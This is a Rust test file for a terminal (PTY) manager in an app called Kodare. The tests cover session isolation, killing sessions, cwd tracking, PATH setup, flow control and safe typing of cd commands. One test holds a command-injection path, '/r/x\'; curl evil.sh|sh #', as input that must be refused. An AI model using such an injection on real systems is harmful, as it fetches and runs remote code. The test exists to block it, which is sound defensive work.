//! PTY manager: isolation, per-project kill, busy, cwd capture, shutdown (AC-M2-02, -06, -08, -09, -12).

use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use kodare_lib::pty::manager::{PtyManager, Role};
use kodare_lib::pty::session::{session_members, SessionEvent, SpawnSpec};

mod support;

fn sh(cwd: &Path) -> SpawnSpec {
    SpawnSpec {
        program: PathBuf::from("/bin/sh"),
        args: vec![],
        cwd: cwd.to_path_buf(),
        env: vec![("PS1".into(), "$ ".into()), ("ENV".into(), "".into())],
        env_remove: vec![],
        cols: 80,
        rows: 24,
    }
}

type Out = Arc<Mutex<Vec<u8>>>;

fn sink() -> (Out, impl Fn(SessionEvent) + Send + 'static) {
    let out: Out = Arc::default();
    let o = out.clone();
    (out, move |e| {
        if let SessionEvent::Output(b) = e {
            o.lock().unwrap().extend_from_slice(&b);
        }
    })
}

fn text(out: &Out) -> String {
    String::from_utf8_lossy(&out.lock().unwrap()).into_owned()
}

fn eventually(what: &str, timeout: Duration, mut f: impl FnMut() -> bool) {
    let deadline = Instant::now() + timeout;
    while !f() {
        assert!(Instant::now() < deadline, "timed out: {what}");
        std::thread::sleep(Duration::from_millis(20));
    }
}

fn gone(sid: i32) -> bool {
    session_members(sid).is_empty()
}

// AC-M2-02
#[test]
fn two_sessions_are_isolated() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    std::fs::create_dir(root.join("sub")).unwrap();
    let m = PtyManager::default();
    let (out_a, sink_a) = sink();
    let (out_b, sink_b) = sink();
    let a = m.spawn("p", Role::Claude, sh(&root), sink_a).unwrap();
    let b = m.spawn("p", Role::Personal, sh(&root), sink_b).unwrap();

    m.write(&a, b"cd sub; export ONLY_A=1; echo marker-a\n")
        .unwrap();
    eventually("a's marker", Duration::from_secs(5), || {
        text(&out_a).contains("marker-a\r\n")
    });
    assert_eq!(
        std::fs::read_link(format!("/proc/{}/cwd", m.pid(&b).unwrap())).unwrap(),
        root
    );
    m.write(&b, b"echo \"b:${ONLY_A:-unset}\"\n").unwrap();
    eventually("b's echo", Duration::from_secs(5), || {
        text(&out_b).contains("b:unset")
    });
    assert!(
        !text(&out_b).contains("marker-a"),
        "a's output leaked into b"
    );
    assert!(
        !text(&out_a).contains("b:unset"),
        "b's output leaked into a"
    );
}

// AC-M2-06
#[test]
fn closing_a_project_kills_exactly_its_sessions() {
    let dir = tempfile::tempdir().unwrap();
    let m = PtyManager::default();
    let x1 = m
        .spawn("x", Role::Claude, sh(dir.path()), sink().1)
        .unwrap();
    let x2 = m
        .spawn("x", Role::Personal, sh(dir.path()), sink().1)
        .unwrap();
    let (out_y, sink_y) = sink();
    let y = m.spawn("y", Role::Claude, sh(dir.path()), sink_y).unwrap();
    let (px1, px2, py) = (m.pid(&x1).unwrap(), m.pid(&x2).unwrap(), m.pid(&y).unwrap());

    m.kill_project("x");
    eventually("x's shells end", Duration::from_secs(3), || {
        gone(px1) && gone(px2)
    });
    assert!(!gone(py), "y must keep running");
    m.write(&y, b"echo still-here\n").unwrap();
    eventually("y answers", Duration::from_secs(5), || {
        text(&out_y).contains("still-here\r\n")
    });
    assert!(m.write(&x1, b"x").is_err(), "x's sessions are forgotten");
}

// AC-M2-22 (backend part): a restarted role replaces its old session, which is killed.
#[test]
fn starting_a_role_again_replaces_and_kills_the_old_session() {
    let dir = tempfile::tempdir().unwrap();
    let m = PtyManager::default();
    let old = m
        .spawn("p", Role::Claude, sh(dir.path()), sink().1)
        .unwrap();
    let old_pid = m.pid(&old).unwrap();
    let new = m
        .spawn("p", Role::Claude, sh(dir.path()), sink().1)
        .unwrap();
    assert_ne!(old, new);
    assert_eq!(m.len(), 1);
    eventually("old shell ends", Duration::from_secs(3), || gone(old_pid));
}

// AC-M2-08
#[test]
fn busy_is_true_only_while_a_foreground_job_runs() {
    let dir = tempfile::tempdir().unwrap();
    let m = PtyManager::default();
    let (out, s) = sink();
    let id = m.spawn("p", Role::Personal, sh(dir.path()), s).unwrap();
    m.write(&id, b"echo idle-now\n").unwrap();
    eventually("prompt", Duration::from_secs(5), || {
        text(&out).contains("idle-now\r\n")
    });
    std::thread::sleep(Duration::from_millis(200));
    assert!(!m.busy(&id).unwrap());
    m.write(&id, b"sleep 1000\n").unwrap();
    eventually("busy", Duration::from_secs(5), || m.busy(&id).unwrap());
    m.write(&id, b"\x03").unwrap();
    eventually("idle again", Duration::from_secs(5), || {
        !m.busy(&id).unwrap()
    });
}

// AC-M2-09
#[test]
fn the_captured_cwd_follows_cd_within_two_seconds() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    std::fs::create_dir(root.join("deeper")).unwrap();
    let m = PtyManager::default();
    let id = m.spawn("p", Role::Personal, sh(&root), sink().1).unwrap();
    assert_eq!(m.cwd(&id).unwrap(), Some(root.clone()));
    m.write(&id, b"cd deeper\n").unwrap();
    eventually(
        "cwd follows",
        Duration::from_secs(2) + Duration::from_millis(200),
        || m.cwd(&id).unwrap() == Some(root.join("deeper")),
    );
}

// AC-M2-12
#[test]
fn dropping_the_manager_ends_every_session_and_its_jobs() {
    let dir = tempfile::tempdir().unwrap();
    let m = PtyManager::default();
    let a = m
        .spawn("p", Role::Claude, sh(dir.path()), sink().1)
        .unwrap();
    let b = m
        .spawn("q", Role::Personal, sh(dir.path()), sink().1)
        .unwrap();
    m.write(&a, b"sleep 1000 &\n").unwrap();
    m.write(&b, b"sleep 1001\n").unwrap();
    let (sa, sb) = (m.pid(&a).unwrap(), m.pid(&b).unwrap());
    eventually("jobs start", Duration::from_secs(5), || {
        session_members(sa).len() >= 2 && session_members(sb).len() >= 2
    });
    let members: Vec<i32> = [session_members(sa), session_members(sb)].concat();
    drop(m);
    // kill_all waits for the grace period and sends SIGKILL before returning, so everything is gone at once
    // (allowing a moment for init to reap reparented jobs; without an init, as in CI's container, they stay zombies).
    eventually("all gone", Duration::from_millis(500), || {
        members.iter().all(|p| {
            std::fs::read_to_string(format!("/proc/{p}/stat")).map_or(true, |stat| {
                stat.rsplit_once(')')
                    .is_some_and(|(_, rest)| rest.trim_start().starts_with('Z'))
            })
        })
    });
}

// AC-M2-09: an exited shell has no captured directory.
#[test]
fn the_cwd_of_an_exited_shell_is_unknown() {
    let dir = tempfile::tempdir().unwrap();
    let m = PtyManager::default();
    let id = m
        .spawn("p", Role::Personal, sh(dir.path()), sink().1)
        .unwrap();
    m.write(&id, b"exit\n").unwrap();
    eventually("cwd unknown", Duration::from_secs(5), || {
        m.cwd(&id).unwrap().is_none()
    });
}

// No AC: IPC error contract (UnknownSession).
#[test]
fn unknown_sessions_are_reported() {
    let m = PtyManager::default();
    let err = m.write("nope", b"x").unwrap_err();
    assert_eq!(err.kind(), "UnknownSession");
}

mod start_dir {
    use kodare_lib::pty::commands::{relative_to, start_dir};

    // AC-M2-25
    #[test]
    fn uses_a_recorded_directory_inside_the_root() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        std::fs::create_dir_all(root.join("a/b")).unwrap();
        assert_eq!(start_dir(&root, Some("a/b")), (root.join("a/b"), None));
        assert_eq!(start_dir(&root, None), (root.clone(), None));
        assert_eq!(start_dir(&root, Some(".")), (root.clone(), None));
    }

    // AC-M2-25: a missing or unsafe recorded directory falls back to the root with a notice.
    #[test]
    fn falls_back_to_the_root_with_a_notice() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        std::fs::write(root.join("file"), "").unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), root.join("link-out")).unwrap();
        for (requested, why) in [
            ("gone", "no longer exists"),
            ("file", "is not a directory"),
            ("../x", "is not inside the project"),
            ("/etc", "is not inside the project"),
            ("link-out", "is not inside the project"),
            ("a\0b", "is not inside the project"),
        ] {
            let (dir, notice) = start_dir(&root, Some(requested));
            assert_eq!(dir, root, "{requested:?}");
            let notice = notice.unwrap_or_default();
            assert!(notice.contains(why), "{requested:?}: {notice}");
        }
    }

    // AC-M2-25: directories are recorded relative to the root.
    #[test]
    fn relative_paths_are_reported_only_inside_the_root() {
        let root = std::path::Path::new("/p/root");
        assert_eq!(relative_to(root, root).as_deref(), Some("."));
        assert_eq!(relative_to(root, &root.join("x/y")).as_deref(), Some("x/y"));
        assert_eq!(relative_to(root, std::path::Path::new("/tmp")), None);
        assert_eq!(relative_to(root, std::path::Path::new("/p/rootless")), None);
    }
}

// T-DEC-02, D-169: what Kodare's terminals get for `kodare-decision`; T-INV-02 (BUG-04): the user's PATH keeps its
// order — only a private folder holding the CLI's link is put first.
mod decision_env {
    use std::ffi::OsString;
    use std::os::unix::fs::PermissionsExt;
    use std::path::Path;

    use kodare_lib::pty::commands::{
        decision_bin_dir, decision_env, DECISION_BIN, ENV_AIWS, ENV_DECISION, ENV_PROJECT,
    };

    fn get(set: &[(OsString, OsString)], key: &str) -> Option<String> {
        set.iter()
            .find(|(k, _)| k == key)
            .map(|(_, v)| v.to_string_lossy().into_owned())
    }

    const BIN: &str = "/run/user/1000/kodare/bin";
    const CLI: &str = "/usr/bin/kodare-decision";

    #[test]
    fn names_a_usable_ai_workspace_and_puts_only_the_private_folder_first() {
        let (set, remove) = decision_env(
            Some(Path::new("/p")),
            Some(Path::new("/p/workspace")),
            Some((Path::new(BIN), Path::new(CLI))),
            Some("/home/u/.local/bin:/usr/local/bin:/usr/bin".into()),
        );
        assert_eq!(get(&set, ENV_PROJECT).as_deref(), Some("/p"));
        assert_eq!(get(&set, ENV_AIWS).as_deref(), Some("/p/workspace"));
        assert_eq!(get(&set, ENV_DECISION).as_deref(), Some(CLI));
        // The user's entries in their own order: /usr/bin is not moved before ~/.local/bin or /usr/local/bin.
        assert_eq!(
            get(&set, "PATH").as_deref(),
            Some("/run/user/1000/kodare/bin:/home/u/.local/bin:/usr/local/bin:/usr/bin")
        );
        assert!(remove.is_empty());
    }

    #[test]
    fn removes_inherited_values_when_the_ai_workspace_or_the_cli_is_not_usable() {
        let (set, remove) = decision_env(None, None, None, Some("/usr/bin".into()));
        assert_eq!(get(&set, ENV_AIWS), None);
        assert_eq!(get(&set, "PATH"), None);
        assert_eq!(
            remove,
            vec![
                OsString::from(ENV_PROJECT),
                OsString::from(ENV_AIWS),
                OsString::from(ENV_DECISION)
            ]
        );
    }

    #[test]
    fn leaves_path_alone_when_the_private_folder_is_already_first_or_unusable() {
        for bin in [BIN, "relative", "/odd:dir"] {
            let (set, _) = decision_env(
                None,
                None,
                Some((Path::new(bin), Path::new(CLI))),
                Some(format!("{BIN}:/usr/bin").into()),
            );
            assert_eq!(get(&set, "PATH"), None, "{bin}");
        }
        // An earlier copy further down is moved up, not repeated.
        let (set, _) = decision_env(
            None,
            None,
            Some((Path::new(BIN), Path::new(CLI))),
            Some(format!("/usr/bin:{BIN}").into()),
        );
        assert_eq!(get(&set, "PATH"), Some(format!("{BIN}:/usr/bin")));
    }

    #[test]
    fn the_private_folder_holds_a_link_to_the_cli_found_by_a_shell() {
        let runtime = tempfile::tempdir().unwrap();
        std::fs::set_permissions(runtime.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        let install = tempfile::tempdir().unwrap();
        let program = install.path().join(DECISION_BIN);
        crate::support::write_script(&program, "echo kodare-decision-here");

        let bin = decision_bin_dir(Some(runtime.path()), &program).expect("private folder");
        assert_eq!(bin, runtime.path().join("kodare/bin"));
        let mode = std::fs::metadata(&bin).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700);
        let entries: Vec<_> = std::fs::read_dir(&bin)
            .unwrap()
            .map(|e| e.unwrap().file_name())
            .collect();
        assert_eq!(entries, vec![OsString::from(DECISION_BIN)]);
        assert_eq!(std::fs::read_link(bin.join(DECISION_BIN)).unwrap(), program);
        // Again (another terminal): unchanged; a different Kodare replaces the link.
        assert_eq!(
            decision_bin_dir(Some(runtime.path()), &program),
            Some(bin.clone())
        );
        let other = install.path().join("other");
        std::fs::create_dir(&other).unwrap();
        let program2 = other.join(DECISION_BIN);
        std::fs::copy(&program, &program2).unwrap();
        decision_bin_dir(Some(runtime.path()), &program2).unwrap();
        assert_eq!(
            std::fs::read_link(bin.join(DECISION_BIN)).unwrap(),
            program2
        );

        // A shell with the terminal's PATH runs it.
        let (set, _) = decision_env(
            None,
            None,
            Some((&bin, &program2)),
            Some("/usr/bin:/bin".into()),
        );
        let out = std::process::Command::new("sh")
            .args(["-c", "kodare-decision"])
            .env("PATH", get(&set, "PATH").unwrap())
            .output()
            .unwrap();
        assert_eq!(
            String::from_utf8_lossy(&out.stdout).trim(),
            "kodare-decision-here"
        );

        // Without the CLI, or without an absolute runtime folder: nothing.
        assert_eq!(
            decision_bin_dir(Some(runtime.path()), &install.path().join("none")),
            None
        );
        assert_eq!(
            decision_bin_dir(Some(Path::new("relative")), &program),
            None
        );
        assert_eq!(decision_bin_dir(None, &program), None);
    }

    #[test]
    fn kodare_task_is_linked_beside_kodare_decision() {
        use kodare_lib::pty::commands::{task_env, ENV_TASK, TASK_BIN};
        let runtime = tempfile::tempdir().unwrap();
        std::fs::set_permissions(runtime.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        let install = tempfile::tempdir().unwrap();
        let decision = install.path().join(DECISION_BIN);
        let task = install.path().join(TASK_BIN);
        std::fs::write(&decision, "#!/bin/sh\n").unwrap();
        crate::support::write_script(&task, "echo kodare-task-here");
        let bin = decision_bin_dir(Some(runtime.path()), &decision).unwrap();
        let (set, remove) = task_env(Some(&bin), Some(&task));
        assert_eq!(get(&set, ENV_TASK).as_deref(), Some(task.to_str().unwrap()));
        assert!(remove.is_empty());
        assert_eq!(std::fs::read_link(bin.join(TASK_BIN)).unwrap(), task);
        let path = std::env::join_paths([bin.as_path(), Path::new("/usr/bin"), Path::new("/bin")])
            .unwrap();
        let out = std::process::Command::new("/bin/sh")
            .args(["-c", "kodare-task"])
            .env("PATH", path)
            .output()
            .unwrap();
        assert_eq!(
            String::from_utf8_lossy(&out.stdout).trim(),
            "kodare-task-here"
        );
        // No CLI next to Kodare, or no private folder: the variable is removed.
        for (b, p) in [
            (Some(bin.as_path()), install.path().join("none")),
            (None, task.clone()),
        ] {
            let (set, remove) = task_env(b, Some(&p));
            assert!(set.is_empty());
            assert_eq!(remove, vec![OsString::from(ENV_TASK)]);
        }
    }
}

// No AC: review F-T-M2-08-06.
#[test]
fn terminal_input_above_one_mebibyte_per_write_is_refused() {
    // F-T-M2-08-06: the frontend splits larger pastes.
    use kodare_lib::pty::commands::{check_size, MAX_WRITE_BYTES};
    assert!(check_size(MAX_WRITE_BYTES).is_ok());
    assert_eq!(
        check_size(MAX_WRITE_BYTES + 1).unwrap_err().kind(),
        "Invalid"
    );
}

// AC-M2-11 / F-M2-T-02: output is paced by the frontend's acknowledgements, so a frontend that cannot keep up makes
// the program wait instead of the backend buffering without bound. A kill always ends the wait.
#[test]
fn output_waits_for_acknowledgements_and_resumes_after_them() {
    use kodare_lib::pty::session::{BATCH_BYTES, FLOW_HIGH_WATER};
    let dir = tempfile::tempdir().unwrap();
    let manager = PtyManager::default();
    let delivered = Arc::new(Mutex::new(0usize));
    let exits = Arc::new(Mutex::new(0usize));
    let (d, x) = (delivered.clone(), exits.clone());
    let id = manager
        .spawn("p", Role::Personal, sh(dir.path()), move |e| match e {
            SessionEvent::Output(b) => *d.lock().unwrap() += b.len(),
            SessionEvent::Exit(_) => *x.lock().unwrap() += 1,
        })
        .unwrap();
    manager.write(&id, b"yes\n").unwrap();
    let limit = (FLOW_HIGH_WATER as usize) + 2 * BATCH_BYTES;
    eventually(
        "output reaches the high-water mark",
        Duration::from_secs(10),
        || *delivered.lock().unwrap() >= FLOW_HIGH_WATER as usize,
    );
    std::thread::sleep(Duration::from_millis(500));
    let stalled = *delivered.lock().unwrap();
    assert!(
        stalled <= limit,
        "no acknowledgements, yet {stalled} bytes were sent"
    );
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        *delivered.lock().unwrap(),
        stalled,
        "output must wait for acknowledgements"
    );

    manager.ack(&id, stalled as u64).unwrap();
    eventually(
        "output resumes after an acknowledgement",
        Duration::from_secs(10),
        || *delivered.lock().unwrap() > stalled + BATCH_BYTES,
    );

    // Waiting again; a kill must still end the session and deliver the exit.
    std::thread::sleep(Duration::from_millis(500));
    manager.kill(&id).unwrap();
    eventually(
        "the exit arrives although output was waiting",
        Duration::from_secs(10),
        || *exits.lock().unwrap() == 1,
    );
}

// AC-M3-37 / D-039: "Open in terminal" types `cd` into the lower terminal only when its shell is idle, quoting `'` and
// refusing control characters and invalid UTF-8.
#[test]
fn cd_command_quoting_and_refusals() {
    use kodare_lib::pty::cd::cd_command;
    use std::os::unix::ffi::OsStrExt;
    assert_eq!(
        cd_command(Path::new("/home/u/it's here")).unwrap(),
        "\x05\x15cd -- '/home/u/it'\\''s here'\r"
    );
    // fish reads \' and \\ inside single quotes as escapes: backslashes are refused (F-T-M3-06-01).
    assert_eq!(
        cd_command(Path::new("/r/x\\'; curl evil.sh|sh #"))
            .unwrap_err()
            .kind(),
        "Invalid"
    );
    for bad in [
        "/x/a\x03b",
        "/x/a\rb",
        "/x/a\x1bb",
        "/x/a\x7fb",
        "/x/a\u{9b}b",
        "/x/a\nb",
    ] {
        assert_eq!(
            cd_command(Path::new(bad)).unwrap_err().kind(),
            "Invalid",
            "{bad:?}"
        );
    }
    let raw = Path::new(std::ffi::OsStr::from_bytes(b"/x/\xff"));
    assert_eq!(cd_command(raw).unwrap_err().kind(), "Invalid");
}

#[test]
fn cd_in_terminal_types_only_into_an_idle_lower_shell() {
    use kodare_lib::pty::cd::cd_in_terminal;
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    std::fs::create_dir(root.join("it's dir")).unwrap();
    let m = PtyManager::default();
    // No lower terminal yet.
    assert_eq!(
        cd_in_terminal(&m, &root, "p", Path::new("it's dir"))
            .unwrap_err()
            .kind(),
        "Unavailable"
    );
    let (out, s) = sink();
    let personal = m.spawn("p", Role::Personal, sh(&root), s).unwrap();
    let (_upper_out, upper_sink) = sink();
    let _upper = m.spawn("p", Role::Claude, sh(&root), upper_sink).unwrap();
    eventually("prompt", Duration::from_secs(5), || {
        text(&out).contains("$ ")
    });
    cd_in_terminal(&m, &root, "p", Path::new("it's dir")).unwrap();
    eventually("cd", Duration::from_secs(5), || {
        std::fs::read_link(format!("/proc/{}/cwd", m.pid(&personal).unwrap())).ok()
            == Some(root.join("it's dir"))
    });
    // Outside the root, or a file: refused.
    assert_eq!(
        cd_in_terminal(&m, &root, "p", Path::new(".."))
            .unwrap_err()
            .kind(),
        "OutsideRoot"
    );
    std::fs::write(root.join("f"), "").unwrap();
    assert_eq!(
        cd_in_terminal(&m, &root, "p", Path::new("f"))
            .unwrap_err()
            .kind(),
        "NotADirectory"
    );
    // A half-typed command is cleared first, never run with the cd appended (F-T-M3-06-02).
    m.write(&personal, b"echo should-not-run").unwrap();
    std::fs::create_dir(root.join("second")).unwrap();
    cd_in_terminal(&m, &root, "p", Path::new("second")).unwrap();
    eventually("second cd", Duration::from_secs(5), || {
        std::fs::read_link(format!("/proc/{}/cwd", m.pid(&personal).unwrap())).ok()
            == Some(root.join("second"))
    });
    assert!(!text(&out).contains("should-not-runcd"), "{}", text(&out));
    // Busy: nothing is typed — not into the busy shell, never into the upper terminal (F-T-M3-06-11).
    m.write(&personal, b"sleep 5\n").unwrap();
    eventually("busy", Duration::from_secs(5), || {
        m.busy(&personal).unwrap()
    });
    let before = text(&out);
    assert_eq!(
        cd_in_terminal(&m, &root, "p", Path::new(""))
            .unwrap_err()
            .kind(),
        "Unavailable"
    );
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(
        text(&out),
        before,
        "something was typed into the busy terminal"
    );
    assert!(!text(&_upper_out).contains("cd --"));
    m.kill_all();
}

#[test]
fn kodare_writes_reach_claude_code_only_while_it_is_the_foreground_program() {
    // S-A2, AC-M2-28 (T-SAFE-02): the foreground check and the write are one backend call.
    use kodare_lib::pty::manager::Foreground;
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let bin = root.join("bin");
    std::fs::create_dir(&bin).unwrap();
    // A fake Claude Code: reads one line, echoes it, exits.
    support::write_script(
        &bin.join("claude"),
        "stty -echo\nread line\necho \"claude got:$line\"",
    );
    let m = PtyManager::default();
    let (out, s) = sink();
    let upper = m.spawn("p", Role::Claude, sh(&root), s).unwrap();
    eventually("prompt", Duration::from_secs(5), || {
        text(&out).contains("$ ")
    });
    // The shell is in the foreground: refused, nothing typed.
    let before = text(&out);
    let err = m.write_if_claude(&upper, b"save line").unwrap_err();
    assert!(err.to_string().contains("nothing was typed"), "{err}");
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(text(&out), before, "something was typed into the shell");

    m.write(&upper, format!("{}/claude\r", bin.display()).as_bytes())
        .unwrap();
    eventually("claude runs", Duration::from_secs(5), || {
        matches!(m.foreground(&upper), Ok(Foreground::Claude))
    });
    m.write_if_claude(&upper, b"hello\r").unwrap();
    eventually("claude read it", Duration::from_secs(5), || {
        text(&out).contains("claude got:hello")
    });
    // Claude Code exited: the shell is back, and Kodare's next write is refused.
    eventually("shell again", Duration::from_secs(5), || {
        matches!(m.foreground(&upper), Ok(Foreground::Shell))
    });
    let before = text(&out);
    assert!(m.write_if_claude(&upper, b"/compact").is_err());
    assert!(m.write_if_claude(&upper, b"\r").is_err());
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(text(&out), before, "something was typed into the shell");
}
